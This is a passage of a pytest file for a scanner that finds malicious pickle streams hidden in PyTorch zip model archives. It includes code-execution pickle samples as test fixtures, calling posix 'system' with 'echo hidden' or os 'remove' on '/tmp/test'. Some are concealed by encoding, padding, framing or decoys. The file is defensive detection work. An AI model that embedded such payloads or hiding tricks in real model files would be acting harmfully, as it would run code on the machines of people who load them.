    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    step = long_probe_bytes - candidate_bytes + 1
    search_start = step + 97
    old_window_start = search_start - candidate_bytes + 1
    expected_window_start = search_start + step - candidate_bytes + 1
    total_size = search_start + step + long_probe_bytes + 100
    value = bytearray(b"!" * total_size)
    value[old_window_start : old_window_start + len(b"OLDOLD!!")] = b"OLDOLD!!"
    value[expected_window_start : expected_window_start + len(b"NEWNEW!!")] = b"NEWNEW!!"

    def recorded_candidate_has_structural_signal(
        window: bytes,
        *,
        fail_closed_on_truncated_extension: bool = True,
        parse_budget_remaining: list[int] | None = None,
        nested_literal_depth: int = 0,
        search_end: int | None = None,
        original_value: bytes | None = None,
        original_offset: int = 0,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        inst_name_validation: pytorch_zip_scanner_module._InstNameValidation | None = None,
        inst_name_offset: int | None = None,
        known_size: int | None = None,
        global_name_inspection: pytorch_zip_scanner_module._GlobalNameInspection | None = None,
    ) -> bool:
        del fail_closed_on_truncated_extension, parse_budget_remaining
        assert nested_literal_depth == 0
        assert original_value is not None
        assert search_end == len(original_value) - original_offset
        assert original_value[original_offset : original_offset + len(window)] == window
        calls.append(window)
        return False

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_security_pickle_candidate_has_structural_signal",
        staticmethod(recorded_candidate_has_structural_signal),
    )

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            bytes(value),
            parse_budget_remaining=[pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
            search_start=search_start,
        )
        is False
    )

    assert calls
    assert calls[0].startswith(b"NEWNEW!!")
    assert not calls[0].startswith(b"OLDOLD!!")


def test_pytorch_zip_trailing_candidate_raw_scan_fails_closed_after_candidate_budget() -> None:
    value = (
        b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
        + (b"X" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES + 10))
        + b"cos\nremove\n(S'/tmp/test'\ntR."
    )

    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is True


def test_pytorch_zip_trailing_candidate_raw_scan_preserves_outer_prefix_state() -> None:
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            b"!\x80\x04N",
            sample_is_prefix=True,
        )
        is True
    )
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            b"!\x80\x04N",
            sample_is_prefix=False,
        )
        is False
    )


def test_pytorch_zip_security_opcode_probe_skips_repeated_none_streams_linearly(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    call_count = 0
    original_genops = pytorch_zip_scanner_module.pickletools.genops

    def counted_genops(sample: bytes) -> Iterator[Any]:
        nonlocal call_count
        call_count += 1
        yield from original_genops(sample)

    monkeypatch.setattr(pytorch_zip_scanner_module.pickletools, "genops", counted_genops)

    assert PyTorchZipScanner._has_security_relevant_pickle_opcode(
        b"N." * 1200 + b"cposix\nsystem\n(S'echo hidden'\ntR."
    )
    assert call_count <= 2


def test_pytorch_zip_storage_probe_does_not_spend_padding_budget_on_ordinary_long_probe(tmp_path: Path) -> None:
    archive_path = tmp_path / "storage_probe_budget.pt"
    storage_blob = b"c" * (70 * 1024)
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data/0", storage_blob)

    result = ScanResult(scanner_name="pytorch_zip")
    scanner = PyTorchZipScanner()
    padding_probe_bytes_remaining = [1]

    with zipfile.ZipFile(archive_path, "r") as archive:
        entry = archive.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            archive,
            entry,
            result,
            max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            padding_probe_bytes_remaining=padding_probe_bytes_remaining,
        )

    assert looks_like_pickle is False
    assert padding_probe_bytes_remaining == [1]


def _probe_pickle_storage_entry(archive_path: Path, storage_blob: bytes) -> bool:
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data/0", storage_blob)

    result = ScanResult(scanner_name="pytorch_zip")
    scanner = PyTorchZipScanner()

    with zipfile.ZipFile(archive_path, "r") as archive:
        entry = archive.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            archive,
            entry,
            result,
            padding_probe_bytes_remaining=[pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES],
        )
    return looks_like_pickle


def test_pytorch_zip_trusted_storage_routes_headerless_binary_stream_at_entry_gate(tmp_path: Path) -> None:
    archive_path = tmp_path / "headerless_binary_storage_gate.pt"
    storage_blob = _pickle_short_binunicode(b"os") + _pickle_short_binunicode(b"system") + b"\x93)R."
    looks_like_pickle = _probe_pickle_storage_entry(archive_path, storage_blob)

    assert looks_like_pickle is True


def test_pytorch_zip_trusted_storage_fails_closed_after_impossible_binunicode8_prefix(tmp_path: Path) -> None:
    archive_path = tmp_path / "impossible_binunicode8_storage_gate.pt"
    security_tail = b"\x80\x04cposix\nsystem\n)R."
    storage_blob = b"\x8d" + (len(security_tail) + 1024).to_bytes(8, "little") + security_tail
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data/0", storage_blob)

    result = ScanResult(scanner_name="pytorch_zip")
    scanner = PyTorchZipScanner()

    with zipfile.ZipFile(archive_path, "r") as archive:
        entry = archive.getinfo("archive/data/0")
        with pytest.raises(ValueError, match="trusted PyTorch storage prefix exceeds pickle discovery probe"):
            scanner._trusted_storage_entry_looks_like_pickle(
                archive,
                entry,
                result,
                padding_probe_bytes_remaining=[pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES],
            )


def test_pytorch_zip_trusted_storage_routes_headerless_byte_literal_at_entry_gate(tmp_path: Path) -> None:
    archive_path = tmp_path / "headerless_byte_literal_storage_gate.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.")
    storage_blob = b"C" + bytes([len(encoded)]) + encoded + b"."
    looks_like_pickle = _probe_pickle_storage_entry(archive_path, storage_blob)

    assert looks_like_pickle is True


@pytest.mark.parametrize(
    ("encoded_extension_literal", "case_name"),
    [
        (b"ggFOMClS", "pop-removes-later-none"),
        (b"ggEoTjEpUg==", "pop-mark-removes-later-mark"),
        (base64.b64encode(b"\x82\x01q\x00N\x9400h\x00)R"), "explicit-memo-before-memoize"),
        (base64.b64encode(b"\x82\x01q\x00](NNNe0)R"), "mark-delimited-appends-before-pop"),
        (base64.b64encode(b"(\x82\x01)o"), "obj-mark-before-extension"),
    ],
)
def test_pytorch_zip_trusted_storage_routes_encoded_extension_callable_after_pop(
    tmp_path: Path,
    encoded_extension_literal: bytes,
    case_name: str,
) -> None:
    archive_path = tmp_path / f"headerless_extension_storage_gate_{case_name}.pt"
    storage_blob = b"C" + bytes([len(encoded_extension_literal)]) + encoded_extension_literal + b"."
    looks_like_pickle = _probe_pickle_storage_entry(archive_path, storage_blob)

    assert looks_like_pickle is True


def test_pytorch_zip_trusted_storage_routes_truncated_encoded_extension_removed_by_pop(tmp_path: Path) -> None:
    archive_path = tmp_path / "headerless_extension_storage_gate_removed_truncated.pt"
    encoded_removed_extension_literal = base64.b64encode(b"\x82\x010)R")
    storage_blob = b"C" + bytes([len(encoded_removed_extension_literal)]) + encoded_removed_extension_literal + b"."
    looks_like_pickle = _probe_pickle_storage_entry(archive_path, storage_blob)

    assert looks_like_pickle is True


def test_pytorch_zip_trusted_storage_skips_raw_extension_bytes_in_nonpickle_storage(tmp_path: Path) -> None:
    archive_path = tmp_path / "headerless_extension_storage_gate_raw_data.pt"
    storage_blob = b"tensor-storage-bytes:\x82\x01:not-a-pickle"
    looks_like_pickle = _probe_pickle_storage_entry(archive_path, storage_blob)

    assert looks_like_pickle is False


@pytest.mark.parametrize(
    ("payload", "case_name"),
    [
        (b"\x82\x01q\x00N\x9400h\x00)R", "memoized_extension"),
        (b"\x82\x01q\x00](NNNe0)R", "mark_delimited_appends_extension"),
        (b"(\x82\x01)o", "obj_mark_extension"),
    ],
)
def test_pytorch_zip_scan_routes_extension_callable_in_referenced_storage(
    tmp_path: Path,
    payload: bytes,
    case_name: str,
) -> None:
    archive_path = tmp_path / f"{case_name}_storage.pt"
    storage_blob = b"S'" + base64.b64encode(payload) + b"'\n."
    storage_blob += b" " * (-len(storage_blob) % 4)
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")
        archive.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(archive_path))

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "unknown"
    assert result.metadata.get("pickle_files") == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.rule_code == "S902" and issue.location is not None and "archive/data/0" in issue.location
        for issue in result.issues
    )


def test_pytorch_zip_scan_routes_raw_literal_extension_before_unknown_opcode(tmp_path: Path) -> None:
    archive_path = tmp_path / "raw_extension_before_unknown_opcode_storage.pt"
    storage_blob = _proto0_string_literal(b"\x82\x01\xff")
    storage_blob += b" " * (-len(storage_blob) % 4)
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")
        archive.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(archive_path))

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "unknown"
    assert result.metadata.get("pickle_files") == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.rule_code == "S902" and issue.location is not None and "archive/data/0" in issue.location
        for issue in result.issues
    )


def test_pytorch_zip_trusted_storage_bounds_nested_byte_literal_discovery(tmp_path: Path) -> None:
    archive_path = tmp_path / "nested_byte_literal_storage.pt"
    storage_blob = b"hello"
    for _ in range(19):
        literal_pickle = b"B" + len(storage_blob).to_bytes(4, "little") + storage_blob + b"."
        storage_blob = b"\x95" + len(literal_pickle).to_bytes(8, "little") + literal_pickle
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data/0", storage_blob)

    result = ScanResult(scanner_name="pytorch_zip")
    scanner = PyTorchZipScanner()

    with zipfile.ZipFile(archive_path, "r") as archive:
        entry = archive.getinfo("archive/data/0")
        started = time.monotonic()
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            archive,
            entry,
            result,
            padding_probe_bytes_remaining=[pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BUDGET_BYTES],
        )

    assert looks_like_pickle is True
    assert time.monotonic() - started < 1.0


def test_pytorch_zip_trusted_storage_bounds_trailing_literal_discovery(tmp_path: Path) -> None:
    archive_path = tmp_path / "trailing_literal_storage.pt"
    storage_blob = b"\x8c\x00." * 20
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data/0", storage_blob)

    result = ScanResult(scanner_name="pytorch_zip")
    scanner = PyTorchZipScanner()

    with zipfile.ZipFile(archive_path, "r") as archive:
        entry = archive.getinfo("archive/data/0")
        started = time.monotonic()
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            archive,
            entry,
            result,
            padding_probe_bytes_remaining=[pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES],
        )

    assert looks_like_pickle is True
    assert time.monotonic() - started < 1.0


@pytest.mark.parametrize(
    "storage_blob",
    [
        pytest.param(b"\x8c\x00." * 20, id="empty-short-binunicode-chain"),
        pytest.param((b"\x95" + (2).to_bytes(8, "little") + b"N.") * 20, id="frame-none-chain"),
    ],
)
def test_pytorch_zip_raw_nested_binary_candidate_bounds_trailing_literal_discovery(storage_blob: bytes) -> None:
    started = time.monotonic()

    should_scan = PyTorchZipScanner._raw_nested_binary_candidate_should_scan(
        storage_blob,
        candidate_is_prefix=False,
    )

    assert should_scan is True
    assert time.monotonic() - started < 1.0


def test_pytorch_zip_discovery_routes_direct_headerless_byte_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_headerless_byte_literal_storage.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.")
    storage_blob = b"C" + bytes([len(encoded)]) + encoded + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_routes_long_headerless_binbytes_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_headerless_binbytes_long_storage.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.")
    byte_literal = (b"A" * 5000) + b" " + encoded + b" "
    storage_blob = b"B" + len(byte_literal).to_bytes(4, "little") + byte_literal + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob)

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_routes_padded_headerless_byte_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_padded_headerless_byte_literal_storage.pt"
    storage_blob = b"C\x06benign." + (b" " * 5000) + b"cposix\nsystem\n)R."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_redundantly_padded_base64_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_redundantly_padded_base64_literal_storage.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.") + b"="
    storage_blob = b"S'" + encoded + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_skips_direct_headerless_byte_literal_near_match(tmp_path: Path) -> None:
    _assert_headerless_byte_near_match(
        tmp_path, ("referenced_headerless_byte_literal_near_match.pt"), (b"C\x06benign."), (b"\x00")
    )


def test_pytorch_zip_discovery_skips_impossible_headerless_binbytes_length(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_impossible_headerless_binbytes_length.pt"
    storage_blob = b"B" + (10_000_000).to_bytes(4, "little") + (b"\x00\x00\x80\x3f" * 2048)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


@pytest.mark.parametrize(
    "prefix",
    [
        pytest.param(b"B" + (10_000_000).to_bytes(4, "little"), id="binbytes"),
        pytest.param(b"C\xff", id="short-binbytes"),
        pytest.param(b"\x8e" + (10_000_000).to_bytes(8, "little"), id="binbytes8"),
        pytest.param(b"\x96" + (10_000_000).to_bytes(8, "little"), id="bytearray8"),
    ],
)
def test_pytorch_zip_discovery_fails_closed_for_impossible_byte_literal_prefix_tail(
    tmp_path: Path,
    prefix: bytes,
) -> None:
    storage_blob = prefix + b"!" * 128 + _malicious_proto0_system_payload()

    result = _scan_referenced_float_storage_blob(
        tmp_path,
        "referenced_impossible_byte_literal_prefix_tail.pt",
        storage_blob,
    )

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_keeps_long_headerless_binbytes_near_match_clean(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_headerless_binbytes_long_near_match.pt"
    byte_literal = (b"A" * 5000) + b" " + base64.b64encode(b"benign") + b" "
    storage_blob = b"B" + len(byte_literal).to_bytes(4, "little") + byte_literal + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob)

    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(
        check.details.get("pickle_filename") == "archive/data/0" and check.status != CheckStatus.PASSED
        for check in result.checks
    )


@pytest.mark.parametrize(
    "storage_blob",
    [
        pytest.param(b"\x8c\xffR\x3f" + (b"\x00\x00\x80\x3f" * 2047), id="truncated-short-binunicode"),
        pytest.param(b"\x8c\x00N\x00" + (b"\x00\x00\x80\x3f" * 2047), id="empty-short-binunicode-none"),
    ],
)
def test_pytorch_zip_discovery_skips_headerless_binary_second_opcode_near_match(
    tmp_path: Path,
    storage_blob: bytes,
) -> None:
    _assert_headerless_opcode_near_match(
        tmp_path, storage_blob, ("referenced_headerless_binary_second_opcode_near_match.pt")
    )


def test_pytorch_zip_discovery_skips_oversized_nul_padding_storage_near_match(tmp_path: Path) -> None:
    _assert_storage_padding_clean(tmp_path, ("referenced_oversized_nul_padding_tensor_noise.pt"), (b"\x00"), (300_002))


def test_pytorch_zip_discovery_scans_malicious_pickle_after_oversized_nul_padding(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_malicious_pickle_after_oversized_nul_padding.pt"
    malicious_tail = b"cposix\nsystem\n(S'echo hidden'\ntR."
    storage_blob = b"N." + (b"\x00" * 300_000) + malicious_tail
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert result.success is False
    assert result.metadata["pickle_verdict"] == "malicious"
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_direct_protocol0_persid_storage_blob(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_direct_protocol0_persid_storage.pt"
    storage_blob = b"Pkey01\n."
    result = _scan_referenced_float_storage(model_path, storage_blob)

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.rule_code == "S212"
        and issue.details.get("opcode") == "PERSID"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_protocol0_persid_near_match_storage_blob(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_protocol0_persid_near_match_storage.pt"
    storage_blob = b"PNG\x00" * 8
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_keeps_large_all_nul_storage_padding_clean(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_large_nul_padding_storage.pt"
    storage_blob = b"N." + (b"\x00" * ((5 * 1024 * 1024) + 2))
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_literal_text_route_ignores_oversized_base64_compatible_noise() -> None:
    assert PyTorchZipScanner._literal_value_has_storage_scan_signal(b"A" * 100_000) is False


def test_pytorch_zip_literal_text_route_bounds_spaced_call_near_match() -> None:
    text = "os . system" + (" " * 60_000) + '"'

    started_at = time.monotonic()
    assert pytorch_zip_scanner_module._LITERAL_MATCHER.matches_text(text) is False
    elapsed = time.monotonic() - started_at

    assert elapsed < 1.0


def test_pytorch_zip_encoded_nested_pickle_route_normalizes_wrapped_tokens() -> None:
    payload = b"cposix\nsystem\n)R."
    base64_token = base64.b64encode(payload)
    wrapped_base64 = base64_token[:8] + b" " + base64_token[8:]
    padded_decoy_then_base64 = b"AAAA==" + base64_token
    hex_token = binascii.hexlify(payload)
    wrapped_hex = hex_token[:16] + b" " + hex_token[16:]

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(wrapped_base64) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(padded_decoy_then_base64) is True
    for separator in (b"!", b"@"):
        punctuated_base64 = separator.join(base64_token[index : index + 4] for index in range(0, len(base64_token), 4))
        assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(punctuated_base64) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(wrapped_hex) is True


def test_pytorch_zip_base64_literal_route_fails_closed_after_suffix_budget() -> None:
    payload = b"cposix\nsystem\n)R."
    token = (b"A=" * (_storage_literals._MAX_BASE64_SEGMENTS + 1)) + base64.b64encode(payload)

    assert _storage_literals.base64_token_segments(token) is None
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(token) is True
    assert pytorch_zip_scanner_module._LITERAL_MATCHER.matches(token) is True


def test_pytorch_zip_base64_literal_route_fails_closed_after_dense_padding_boundaries() -> None:
    token = b"".join(b"A=" for _ in range(_storage_literals._MAX_BASE64_SEGMENTS + 1)) + b"AAAA"

    assert _storage_literals.base64_token_segments(token) is None


@pytest.mark.parametrize("encoding", ["base64", "hex"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_encoded_candidate_boundary_preserves_global(
    tmp_path: Path, encoding: str, security_signal: bool
) -> None:
    decoys = b"(~" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    stream = b"cmod\nrun\n)R." if security_signal else b"cmod;run;)R."
    payload = decoys + stream
    encoded = base64.b64encode(payload) if encoding == "base64" else binascii.hexlify(payload)

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(encoded) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "encoded-boundary.pt", _pickle_binbytes(encoded))
    if security_signal:
        assert result.success is False
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert "pickle_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(issue.message == "Encoded pickle payload detected" for issue in result.issues)
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("security_signal", [False, True])
@pytest.mark.parametrize(
    "operand", [b"Jc\x00\x00\x00", b"Kc", b"Gc\x00\x00\x00\x00\x00\x00\x00", b"\x8a\x01c", b"\x8b\x01\x00\x00\x00c"]
)
def test_pytorch_zip_trailing_operand_boundary_preserves_next_opcode(
    tmp_path: Path, operand: bytes, security_signal: bool
) -> None:
    stream = b"cmod\nrun\n)R." if security_signal else b"N."
    value = operand + stream

    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "operand-boundary.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_fallback_proto_operand_cannot_hide_global(tmp_path: Path, security_signal: bool) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    stream = b"cmod\nrun\n)R." if security_signal else b"N."
    payload = b"!" * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + stream
    value = decoys + b"\x80\x8b" + len(payload).to_bytes(4, "little") + payload + b"."

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, search_start=len(decoys)
        )
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "proto-operand.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_fallback_frame_length_cannot_hide_global(security_signal: bool) -> None:
    decoys = b"(j" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    frame_size = 0x20008B
    prefix = b"N0" * 4093
    operation = b"cmod\nrun\n)R0" if security_signal else b"N0"
    literal_size = frame_size - len(prefix) - len(operation) - 6
    body = prefix + operation + b"B" + literal_size.to_bytes(4, "little") + b"!" * literal_size + b"."
    framed = b"\x95" + len(body).to_bytes(8, "little") + body
    opcodes = {op.name for op, _arg, _pos in pickletools.genops(framed)}
    assert len(body) == frame_size
    assert ("GLOBAL" in opcodes and "REDUCE" in opcodes) is security_signal

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            decoys + framed, search_start=len(decoys)
        )
        is security_signal
    )


def test_pytorch_zip_invalid_frame_length_does_not_mask_overlapping_global() -> None:
    value = b"\x95cmod\nf\n."

    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0) is None
    assert PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(value) is True


@pytest.mark.parametrize("noise_size", [256 * 1024, 512 * 1024])
@pytest.mark.parametrize("marker", [b"h", b"j"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_later_windows_bound_fixed_operand_work(
    monkeypatch: pytest.MonkeyPatch, noise_size: int, marker: bytes, security_signal: bool
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at

    def counted_span(
        value: bytes,
        literal_opcode_start: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(
            value,
            literal_opcode_start,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_span_starting_at", staticmethod(counted_span))
    decoys = b"(j" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    value = decoys + marker * noise_size + b"NNNNN."
    if security_signal:
        value += b"cmod\nrun\n)R."

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, search_start=len(decoys)
        )
        is security_signal
    )
    assert calls <= 6 * len(value)


@pytest.mark.parametrize("noise_size", [64 * 1024, 128 * 1024])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_fallback_bounds_rejected_persistent_id_span_searches(
    monkeypatch: pytest.MonkeyPatch, noise_size: int, security_signal: bool
) -> None:
    searched_bytes = 0
    original = PyTorchZipScanner._raw_nested_pickle_literal_spans_in_range

    def counted_spans(
        value: bytes,
        search_start: int,
        search_end: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> Iterator[tuple[int, int, int]]:
        nonlocal searched_bytes
        searched_bytes += search_end - search_start
        return original(
            value,
            search_start,
            search_end,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_spans_in_range", staticmethod(counted_spans))
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    noise = b"Q!" * (noise_size // 2)
    assert PyTorchZipScanner._raw_nested_persistent_id_opcode_seen(noise, [64]) is False
    assert searched_bytes <= len(noise)
    searched_bytes = 0
    value = decoys + noise + (b"Q." if security_signal else b"N.")

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, search_start=len(decoys)
        )
        is security_signal
    )
    assert searched_bytes <= 4 * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES * len(value)


@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_persistent_id_search_reinspects_operand_boundary(security_signal: bool) -> None:
    value = b"KQ" + (b"Q." if security_signal else b"N.")

    assert PyTorchZipScanner._raw_nested_persistent_id_opcode_seen(value, [64]) is security_signal


@pytest.mark.parametrize(
    "scan_kind", ["literal", "trailing", "inst", "inst_local", "memo_tail", "prior_mark", "memo_context"]
)
@pytest.mark.parametrize("security_signal", [False, True])
@pytest.mark.parametrize("repeats", [512, 1024])
def test_pytorch_zip_operand_recovery_work_is_linear(
    monkeypatch: pytest.MonkeyPatch, scan_kind: str, security_signal: bool, repeats: int
) -> None:
    searched_bytes = 0
    original = PyTorchZipScanner._raw_nested_pickle_literal_spans_in_range

    def counted_spans(
        value: bytes,
        search_start: int,
        search_end: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> Iterator[tuple[int, int, int]]:
        nonlocal searched_bytes
        searched_bytes += search_end - search_start
        return original(
            value,
            search_start,
            search_end,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_spans_in_range", staticmethod(counted_spans))
    if scan_kind in {"literal", "trailing"}:
        value = b"Kc" * repeats + (b"cmod\nrun\n)R." if security_signal else b"N.")
        if scan_kind == "literal":
